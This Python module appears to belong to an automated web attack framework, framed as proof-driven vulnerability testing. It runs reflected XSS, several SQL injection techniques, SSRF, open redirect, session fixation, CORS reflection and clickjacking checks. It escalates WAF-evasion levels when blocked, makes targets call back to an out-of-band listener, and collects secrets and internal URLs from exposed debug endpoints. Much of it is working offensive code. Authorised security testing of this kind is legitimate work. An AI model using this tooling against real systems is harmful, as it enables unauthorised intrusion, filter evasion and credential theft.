"""Attack module 1: web and session security (M02-02).

Each test follows the same four beats, which is the whole method in small:

    hypothesise  ->  inspect the context  ->  build a fitting payload  ->  PROVE it

Nothing is reported from the first three beats. Only a passing proof from
verify.py turns a hypothesis into a finding.
"""
from __future__ import annotations

import re
import secrets
from urllib.parse import quote, urlencode

from . import payloads as P
from .context import find_sinks, measure_survival, sql_context
from .report import curl_for
from .verify import (Evidence, Hypothesis, browser_xss, differential, oob_callback, sql_boolean, sql_computed,
                     sql_timing, state_change)

URL_PARAM = re.compile(r"^(url|link|target|src|dest|callback|webhook|uri|next|to|return|redirect|goto)$", re.I)
SECRET_KEY = re.compile(r"(secret|api[_-]?key|token|password|passwd|private)", re.I)
SENSITIVE_FORM = re.compile(r"(close|delete|deactivate|transfer|pay|password|settings)", re.I)
XSS_CLASS = {"html_text": "xss_reflected_html", "html_attr": "xss_reflected_attr", "js_string": "xss_reflected_js",
             "js_code": "xss_reflected_js"}


def _query_endpoints(ctx):
    return [ep for ep in ctx.mem.endpoints.values()
            if ep.method == "GET" and "{" not in ep.path and any(p.location == "query" for p in ep.params)]


def _build(ctx, ep, name: str, value: str) -> str:
    """URL for `ep` with one parameter replaced and the others left at their example values."""
    pairs = {p.name: p.example for p in ep.params if p.location == "query"}
    pairs[name] = value
    return ctx.url(ep.path) + "?" + urlencode(pairs)


# ---------------------------------------------------------------------- XSS
def test_xss(ctx) -> None:
    for ep in _query_endpoints(ctx):
        for prm in [p for p in ep.params if p.location == "query"]:
            target = f"GET {ep.path} {prm.name}"
            hyp = Hypothesis("xss_reflected_html", target, f"parameter '{prm.name}' takes free text that may be echoed")
            marker = "mob" + secrets.token_hex(4)
            resp = ctx.t.get(_build(ctx, ep, prm.name, marker))
            sinks = find_sinks(resp.text, marker) if resp.status == 200 else []
            if not sinks:
                ctx.reject(hyp, Evidence.no("reflection_check", "the value is not reflected in the response"))
                continue
            done = False
            for index, sink in enumerate(sinks):
                if done or sink.kind == "html_comment":
                    continue
                a, b = "mq" + secrets.token_hex(3), "mz" + secrets.token_hex(3)
                probe = ctx.t.get(_build(ctx, ep, prm.name, a + "".join(["<", ">", '"', "'", "\\", "`"]) + b))
                sink.survives = measure_survival(probe.text, a, b, index)
                ctx.mem.note(f"{target}: sink {index} is {sink.describe()}")
                hyp = Hypothesis(XSS_CLASS[sink.kind], target, f"value lands in {sink.describe()}")
                found = _try_xss(ctx, ep, prm, sink, hyp)
                done = done or found
            if not done:
                ctx.reject(Hypothesis("xss_reflected_html", target, "value is reflected"),
                           Evidence.no("headless_browser_dom_execution", "reflected, but every context-fitted payload was encoded, stripped or blocked"))


def _try_xss(ctx, ep, prm, sink, hyp) -> bool:
    target = hyp.target
    for evasion in ctx.levels(3):
        token = ctx.oob.new_token()
        for cand in P.xss_payloads(sink, ctx.oob.url(token), evasion):
            payload = cand["payload"]
            if ctx.mem.failed_before(target, re.sub(re.escape(token), "T", payload)):
                continue
            url = _build(ctx, ep, prm.name, payload)
            resp = ctx.t.get(url)
            if resp.blocked_by:
                ctx.mem.remember_failure(target, re.sub(re.escape(token), "T", payload), f"blocked by {resp.blocked_by}")
                ctx.adapt(f"{target}: {resp.blocked_by} blocked the payload; rewriting it (evasion level {evasion + 1})")
                break                                   # same level will be blocked again: mutate
            if token not in resp.text:
                ctx.mem.remember_failure(target, re.sub(re.escape(token), "T", payload), "payload was stripped or encoded")
                continue
            evidence = browser_xss(ctx.oob, url, token, resp.text)
            if evidence.ok:
                finding = ctx.accept(hyp, evidence, endpoint={"method": "GET", "url": ctx.url(ep.path), "path": ep.path, "param": prm.name},
                                     poc_steps=[{"n": 1, "action": "Open this URL in a browser", "url": url},
                                                {"n": 2, "action": "The injected script calls the tester's listener", "expect": f"GET /x/{token}"}],
                                     description=f"The '{prm.name}' parameter is written into {sink.describe()}. "
                                                 f"Payload used: {cand['why']}." + (f" WAF evasion level {evasion} was needed." if evasion else ""),
                                     curl=curl_for("GET", url))
                ctx.mem.grant("XSS_REFLECTED", path=ep.path, param=prm.name, sink=sink.kind, quote=sink.quote,
                              survives=sink.survives, evasion=evasion, vector=cand["why"], finding_id=finding["finding_id"],
                              others={p.name: p.example for p in ep.params if p.location == "query" and p.name != prm.name})
                return True
            ctx.mem.remember_failure(target, re.sub(re.escape(token), "T", payload), "reflected but did not execute")
    return False


# ---------------------------------------------------------------------- SQLi
def test_sqli(ctx) -> None:
    for ep in _query_endpoints(ctx):
        for prm in [p for p in ep.params if p.location == "query"]:
            target = f"GET {ep.path} {prm.name}"
            base_value = prm.example or "1"
            base = ctx.t.get(_build(ctx, ep, prm.name, base_value))
            if base.status not in (200, 404):
                continue
            hyp_reason = f"parameter '{prm.name}' looks like it selects database rows"
            # --- error based: a lone quote should not change server behaviour
            broken = ctx.t.get(_build(ctx, ep, prm.name, base_value + "'"))
            engine = sql_context(broken.text)
            if engine:
                hyp = Hypothesis("sqli_error", target, f"a single quote produced a {engine} error message")
                if _union(ctx, ep, prm, hyp, engine):
                    continue
            # --- boolean blind
            hyp = Hypothesis("sqli_boolean_blind", target, hyp_reason)
            if _boolean(ctx, ep, prm, hyp, base_value, base.text):
                continue
            # --- time blind
            hyp = Hypothesis("sqli_time_blind", target, hyp_reason)
            if not _timing(ctx, ep, prm, hyp):
                ctx.reject(Hypothesis("sqli_error", target, hyp_reason),
                           Evidence.no("sql_probes", "no SQL error, no boolean split and no timing shift: input is handled safely"))


def _union(ctx, ep, prm, hyp, engine) -> bool:
    for evasion in ctx.levels(2):
        waf = False
        for columns in range(1, 9):
            payload = P.union_payloads(columns, evasion)
            url = _build(ctx, ep, prm.name, payload)
            resp = ctx.t.get(url)
            if resp.blocked_by:
                waf = True
                ctx.adapt(f"{hyp.target}: {resp.blocked_by} blocked UNION SELECT; switching to comment-separated keywords")
                break
            evidence = sql_computed(resp.text, payload, P.SQL_MARKER)
            if evidence.ok:
                ctx.accept(hyp, evidence, endpoint={"method": "GET", "url": ctx.url(ep.path), "path": ep.path, "param": prm.name},
                           poc_steps=[{"n": 1, "action": f"Send a UNION SELECT with {columns} column(s)", "url": url},
                                      {"n": 2, "action": "Read the computed marker in the page", "expect": P.SQL_MARKER}],
                           description=f"The '{prm.name}' parameter is concatenated into a {engine} query. A UNION SELECT with "
                                       f"{columns} columns returns attacker-chosen data, and raw database errors are shown.",
                           curl=curl_for("GET", url))
                ctx.mem.grant("SQLI", path=ep.path, param=prm.name, columns=columns, engine=engine)
                return True
        if not waf:
            break
    ctx.reject(hyp, Evidence.no("sql_computed_marker", "database errors are shown but no UNION column count returned the computed marker"))
    return False


def _boolean(ctx, ep, prm, hyp, base_value, base_text) -> bool:
    fetch = lambda suffix: ctx.t.get(_build(ctx, ep, prm.name, base_value + suffix), dedupe=False).text
    for evasion in ctx.levels(2):
        blocked = False
        for pair in P.boolean_pairs(evasion):
            first = ctx.t.get(_build(ctx, ep, prm.name, base_value + pair["true"]), dedupe=False)
            if first.blocked_by:
                blocked = True
                ctx.adapt(f"{hyp.target}: {first.blocked_by} blocked '1=1'; using an inequality instead")
                break
            evidence = sql_boolean(fetch, pair["true"], pair["false"], base_text)
            if evidence.ok:
                t_url, f_url = (_build(ctx, ep, prm.name, base_value + pair[k]) for k in ("true", "false"))
                ctx.accept(hyp, evidence, endpoint={"method": "GET", "url": ctx.url(ep.path), "path": ep.path, "param": prm.name},
                           poc_steps=[{"n": 1, "action": "TRUE condition returns the normal page", "url": t_url},
                                      {"n": 2, "action": "FALSE condition returns an empty page", "url": f_url}],
                           description=f"The '{prm.name}' parameter is concatenated into a {pair['context']} SQL context. "
                                       "Errors are hidden, but TRUE and FALSE conditions change the result, which lets an "
                                       "attacker read data one bit at a time.", curl=curl_for("GET", t_url))
                return True
        if not blocked:
            break
    return False


def _timing(ctx, ep, prm, hyp) -> bool:
    for evasion in ctx.levels(2):
        blocked = False
        for cand in P.time_payloads(350, evasion):
            template = cand["payload"]
            timed = lambda ms: ctx.t.get(_build(ctx, ep, prm.name, template.replace("350", str(ms))), dedupe=False).elapsed_ms
            screen = ctx.t.get(_build(ctx, ep, prm.name, template), dedupe=False)
            if screen.blocked_by:
                blocked = True
                ctx.adapt(f"{hyp.target}: {screen.blocked_by} blocked sleep(); adding whitespace before the parenthesis")
                break
            if screen.elapsed_ms < 280:
                continue                                   # no delay at all: not worth a full statistical test
            evidence = sql_timing(timed, 350)
            if evidence.ok:
                url = _build(ctx, ep, prm.name, template)
                ctx.accept(hyp, evidence, endpoint={"method": "GET", "url": ctx.url(ep.path), "path": ep.path, "param": prm.name},
                           poc_steps=[{"n": 1, "action": "Send the delayed payload and time it", "url": url},
                                      {"n": 2, "action": "Send the same payload with sleep(0) and compare"}],
                           description=f"The response body never changes, but a database sleep injected through '{prm.name}' "
                                       f"delays the answer by the requested time ({cand['context']}).", curl=curl_for("GET", url))
                return True
        if not blocked:
            break
    return False


# ------------------------------------------------------------ SSRF / redirect
def test_ssrf_and_redirect(ctx) -> None:
    internal = ctx.mem.capabilities.get("INTERNAL_URL", {}).get("url") or ctx.url("/internal/metadata")
    for ep in list(ctx.mem.endpoints.values()):
        for prm in ep.params:
            if not URL_PARAM.search(prm.name) and not re.match(r"^(https?://|/)", prm.example or ""):
                continue
            target = f"{ep.method} {ep.path} {prm.name}"
            token = ctx.oob.new_token()
            oob_url = ctx.oob.url(token)
            send = lambda value, **kw: (ctx.t.get(_build(ctx, ep, prm.name, value), **kw) if ep.method == "GET"
                                        else ctx.t.post(ctx.url(ep.path), data={prm.name: value}, **kw))
            resp = send(oob_url)
            # --- open redirect: the server sends the browser to our URL
            if resp.status in (301, 302, 303, 307, 308):
                hyp = Hypothesis("open_redirect", target, f"'{prm.name}' controls a redirect")
                location = resp.headers.get("location", "")
                ev = differential(f"The server answered {resp.status} with 'Location: {location}', an attacker-chosen external URL.",
                                  location == oob_url, location=location)
                if ctx.gate_ok(hyp, ev):
                    url = _build(ctx, ep, prm.name, oob_url)
                    f = ctx.accept(hyp, ev, endpoint={"method": ep.method, "url": ctx.url(ep.path), "path": ep.path, "param": prm.name},
                                   poc_steps=[{"n": 1, "action": "Request the redirect endpoint with an external URL", "url": url},
                                              {"n": 2, "action": "Read the Location header", "expect": oob_url}],
                                   description=f"The '{prm.name}' parameter is used as the redirect target without validation.",
                                   curl=curl_for("GET", url), _pre_gated=True)
                    ctx.mem.grant("OPEN_REDIRECT", path=ep.path, param=prm.name, finding_id=f["finding_id"])
                continue
            # --- SSRF: the SERVER fetches our URL
            hyp = Hypothesis("ssrf_blind" if ep.method == "POST" else "ssrf", target, f"'{prm.name}' looks like a URL the server may fetch")
            ev = oob_callback(ctx.oob, token, "The target server itself requested the tester's URL",
                              timeout=7.0 if ep.method == "POST" else 3.0)
            if not ev.ok:
                ctx.reject(hyp, ev)
                continue
            agent = ev.details["callback"]["user_agent"]
            if "Mozilla" in agent and re.search(r"Chrome|Edg|Safari|Firefox", agent):
                # A person's browser opened the link. That is a "someone will click it" primitive, not SSRF.
                ctx.mem.grant("VICTIM_VISITS", path=ep.path, param=prm.name)
                ctx.mem.note(f"{target}: submitted links are opened by a real browser ({agent[:40]})")
                ctx.reject(hyp, Evidence.no("out_of_band_callback", "the callback came from a person's browser, not from the server: "
                                            "this is a link-review feature, not SSRF"))
                continue
            blind = f"mobius-oob:{token}" not in resp.text or ep.method == "POST"
            hyp.vuln_class = "ssrf_blind" if blind else "ssrf"
            url = _build(ctx, ep, prm.name, oob_url) if ep.method == "GET" else ctx.url(ep.path)
            f = ctx.accept(hyp, ev, endpoint={"method": ep.method, "url": ctx.url(ep.path), "path": ep.path, "param": prm.name},
                           poc_steps=[{"n": 1, "action": f"Submit a URL you control in '{prm.name}'", "url": url},
                                      {"n": 2, "action": "Watch your listener for a request from the server", "expect": f"/x/{token}"}],
                           description=f"The server fetches any URL given in '{prm.name}'" + (" and returns nothing (blind)." if blind else " and shows the response."),
                           curl=curl_for(ep.method, url, data="" if ep.method == "GET" else f"{prm.name}={oob_url}"))
            if not blind:
                direct = send(internal)
                filtered = bool(re.search(r"(blocked|not allowed|forbidden|internal)", direct.text, re.I)) and "access_key" not in direct.text
                ctx.mem.grant("SSRF", path=ep.path, param=prm.name, finding_id=f["finding_id"], filtered=filtered, internal=internal)
                ctx.mem.note(f"{target}: direct request to the internal URL was {'refused by a denylist' if filtered else 'allowed'}")


# -------------------------------------------------------------------- sessions
def test_sessions(ctx) -> None:
    acct = ctx.accounts
    if not acct:
        return
    login = ctx.mem.find(path_like=r"/login$")
    me = ctx.me_endpoint()
    # --- cookie flags
    cookie_name, raw = acct["cookie_name"], acct["set_cookie"]
    if cookie_name:
        hyp = Hypothesis("cookie_no_httponly", f"cookie {cookie_name}", "session cookies should not be readable by script")
        ev = differential(f"Login answered 'Set-Cookie: {raw.split('=')[0]}=<value>; {'; '.join(raw.split(';')[1:]).strip()}' with no HttpOnly attribute, "
                          "so document.cookie exposes the session identifier.", "httponly" not in raw.lower(), set_cookie_attributes=raw.split(";")[1:])
        if ctx.gate_ok(hyp, ev):
            f = ctx.accept(hyp, ev, endpoint={"method": "POST", "url": ctx.url("/login"), "path": "/login", "param": cookie_name},
                           poc_steps=[{"n": 1, "action": "Sign in and inspect the Set-Cookie response header"}],
                           description="The session cookie is set without HttpOnly (and without SameSite or Secure).", _pre_gated=True)
            ctx.mem.grant("COOKIE_NO_HTTPONLY", name=cookie_name, finding_id=f["finding_id"])
    # --- session fixation
    if login and cookie_name and me:
        chosen = "fixed" + secrets.token_hex(6)
        hyp = Hypothesis("session_fixation", "GET /login " + cookie_name, "the login page may accept a session id from the URL")
        login_path = login[0].path
        pre = ctx.t.get(ctx.url(login_path), params={cookie_name: chosen}, session="victim-browser")
        if any(chosen in c for c in pre.set_cookies):
            user = ctx.register_account("fix")
            ctx.t.post(ctx.url(login_path), data={"username": user["username"], "password": user["password"]}, session="victim-browser")
            who = ctx.t.get(ctx.url(me.path), cookies={cookie_name: chosen}, dedupe=False).json() or {}
            ev = state_change(f"A session id chosen by the attacker ({chosen}) was planted before login. After the victim signed in, "
                              f"a second client presenting only that id was authenticated as '{who.get('username')}'.",
                              who.get("username") == user["username"], planted_id=chosen)
            if ctx.gate_ok(hyp, ev):
                ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url("/login"), "path": "/login", "param": cookie_name},
                           poc_steps=[{"n": 1, "action": "Victim opens the crafted link", "url": ctx.url("/login") + f"?{cookie_name}={chosen}"},
                                      {"n": 2, "action": "Victim signs in normally"},
                                      {"n": 3, "action": f"Attacker calls {me.path} with Cookie: {cookie_name}={chosen}", "expect": "victim's profile"}],
                           description="The application accepts a session identifier from the query string and keeps it after login.",
                           _pre_gated=True)
        else:
            ctx.reject(hyp, Evidence.no("server_state_change", "the login page ignores session ids supplied in the URL"))
    # --- CORS
    if me:
        hyp = Hypothesis("cors_misconfig", f"GET {me.path}", "authenticated JSON endpoints must restrict cross-origin reads")
        o1, o2 = "https://evil-one.example", "https://evil-two.example"
        r1 = ctx.t.get(ctx.url(me.path), headers={"Origin": o1}, session="A")
        r2 = ctx.t.get(ctx.url(me.path), headers={"Origin": o2}, session="A")
        reflects = (r1.headers.get("access-control-allow-origin") == o1 and r2.headers.get("access-control-allow-origin") == o2
                    and r1.headers.get("access-control-allow-credentials") == "true")
        ev = differential(f"Two unrelated origins were each echoed back in Access-Control-Allow-Origin together with "
                          f"Access-Control-Allow-Credentials: true on {me.path}, which returns the signed-in user's profile.",
                          reflects, origins_tested=[o1, o2])
        if ctx.gate_ok(hyp, ev):
            f = ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(me.path), "path": me.path, "param": "Origin"},
                           poc_steps=[{"n": 1, "action": f"Send Origin: {o1} with a valid session", "expect": f"Access-Control-Allow-Origin: {o1}"}],
                           description="Any website can read authenticated responses from this endpoint in a visitor's browser.",
                           curl=curl_for("GET", ctx.url(me.path), headers={"Origin": o1}), _pre_gated=True)
            ctx.mem.grant("CORS_REFLECT", path=me.path, finding_id=f["finding_id"])
    # --- clickjacking
    for ep in ctx.mem.endpoints.values():
        if ep.method == "GET" and SENSITIVE_FORM.search(ep.path):
            page = ctx.t.get(ctx.url(ep.path), session="A")
            if page.status != 200 or "<form" not in page.text.lower():
                continue
            hyp = Hypothesis("clickjacking", f"GET {ep.path}", "state-changing pages must refuse to be framed")
            csp = page.headers.get("content-security-policy", "")
            unprotected = "x-frame-options" not in page.headers and "frame-ancestors" not in csp
            ev = differential(f"{ep.path} contains a state-changing form and is served without X-Frame-Options and without a "
                              "CSP frame-ancestors directive, so it can be loaded invisibly inside an attacker's page.",
                              unprotected, headers_present=sorted(page.headers))
            if ctx.gate_ok(hyp, ev):
                ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(ep.path), "path": ep.path, "param": ""},
                           poc_steps=[{"n": 1, "action": f"Embed {ctx.url(ep.path)} in an <iframe> on another site"}],
                           description="A sensitive confirmation page can be framed by another site.", _pre_gated=True)
            break


# ------------------------------------------------------------------ info leak
def test_info_leak(ctx) -> None:
    for ep in list(ctx.mem.endpoints.values()):
        if ep.source != "wordlist" or ep.method != "GET":
            continue
        resp = ctx.t.get(ctx.url(ep.path))
        doc = resp.json()
        if resp.status != 200 or not isinstance(doc, dict) or "openapi" in doc or "endpoints" in doc:
            continue
        flat = _flatten(doc)
        leaked = {k: v for k, v in flat.items() if SECRET_KEY.search(k) and isinstance(v, str) and len(v) >= 8 and set(v) != {"*"}}
        hyp = Hypothesis("info_leak_debug", f"GET {ep.path}", "well-known debug path answered without authentication")
        ev = differential(f"{ep.path} is reachable without authentication and returns configuration including "
                          f"{', '.join(sorted(leaked))} (values withheld from this report).", bool(leaked), keys=sorted(leaked))
        if not ctx.gate_ok(hyp, ev):
            continue
        f = ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(ep.path), "path": ep.path, "param": ""},
                       poc_steps=[{"n": 1, "action": "Request the debug endpoint anonymously", "url": ctx.url(ep.path)}],
                       description="A debug endpoint left enabled in production exposes secrets and internal addresses.",
                       curl=curl_for("GET", ctx.url(ep.path)), _pre_gated=True)
        for key, value in leaked.items():
            ctx.mem.secrets[key] = {"value": value, "source": ep.path}
        ctx.mem.grant("LEAKED_SECRETS", path=ep.path, keys=sorted(leaked), finding_id=f["finding_id"])
        for key, value in flat.items():
            if isinstance(value, str) and re.match(r"^https?://", value) and "internal" in value:
                ctx.mem.grant("INTERNAL_URL", url=value, learned_from=ep.path)
                ctx.mem.note(f"leak reveals an internal URL: {value}")


def _flatten(doc, prefix: str = "") -> dict:
    out = {}
    if isinstance(doc, dict):
        for k, v in doc.items():
            out.update(_flatten(v, f"{prefix}{k}." if isinstance(v, (dict, list)) else f"{prefix}{k}"))
    elif isinstance(doc, list):
        for i, v in enumerate(doc):
            out.update(_flatten(v, f"{prefix}{i}."))
    else:
        out[prefix.rstrip(".")] = doc
    return out


def run(ctx) -> None:
    ctx.stage("exploit:web")
    test_info_leak(ctx)
    test_xss(ctx)
    test_sqli(ctx)
    test_ssrf_and_redirect(ctx)
    test_sessions(ctx)
